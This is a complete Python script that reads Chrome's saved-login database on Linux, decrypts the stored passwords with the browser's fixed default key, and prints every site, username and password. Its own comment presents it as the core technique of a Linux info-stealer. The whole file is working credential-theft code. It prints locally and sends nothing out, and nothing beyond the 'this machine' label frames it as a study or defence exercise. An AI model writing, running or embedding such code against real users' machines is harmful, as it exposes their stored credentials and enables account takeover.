#!/usr/bin/env python3
# peek-passwords.py - reads Chrome's saved logins on THIS machine and prints them.
# The real technique a Linux info-stealer uses: AES-decrypt the saved passwords.
import sqlite3, shutil, os, glob, tempfile
try:
    from Crypto.Cipher import AES
    from Crypto.Protocol.KDF import PBKDF2
    from Crypto.Hash import SHA1
except ModuleNotFoundError:          # Debian/Ubuntu ship pycryptodome as Cryptodome
    from Cryptodome.Cipher import AES
    from Cryptodome.Protocol.KDF import PBKDF2
    from Cryptodome.Hash import SHA1

DB  = os.path.expanduser("~/.config/google-chrome/Default/Login Data")
KEY = PBKDF2(b"peanuts", b"saltysalt", dkLen=16, count=1, hmac_hash_module=SHA1)

def decrypt(blob):
    if not blob:
        return ""
    if blob[:3] in (b"v10", b"v11"):
        blob = blob[3:]
    try:
        dec = AES.new(KEY, AES.MODE_CBC, b" " * 16).decrypt(blob)
        return dec[:-dec[-1]].decode("utf-8", "replace")
    except Exception:
        return "<could not decrypt>"

if not os.path.exists(DB):
    print("[!] No Chrome password database found."); raise SystemExit

tmp = tempfile.mkdtemp()
for f in glob.glob(DB + "*"):        # copy so a running Chrome can't lock us out
    shutil.copy2(f, os.path.join(tmp, os.path.basename(f)))
con  = sqlite3.connect(os.path.join(tmp, "Login Data"))
rows = con.execute("SELECT origin_url, username_value, password_value FROM logins").fetchall()
con.close()

print(f"\n[*] Found {len(rows)} saved login(s) in this browser:\n")
for url, user, pw in rows:
    print(f"  [+] {url}")
    print(f"      username: {user}")
    print(f"      password: {decrypt(pw)}\n")
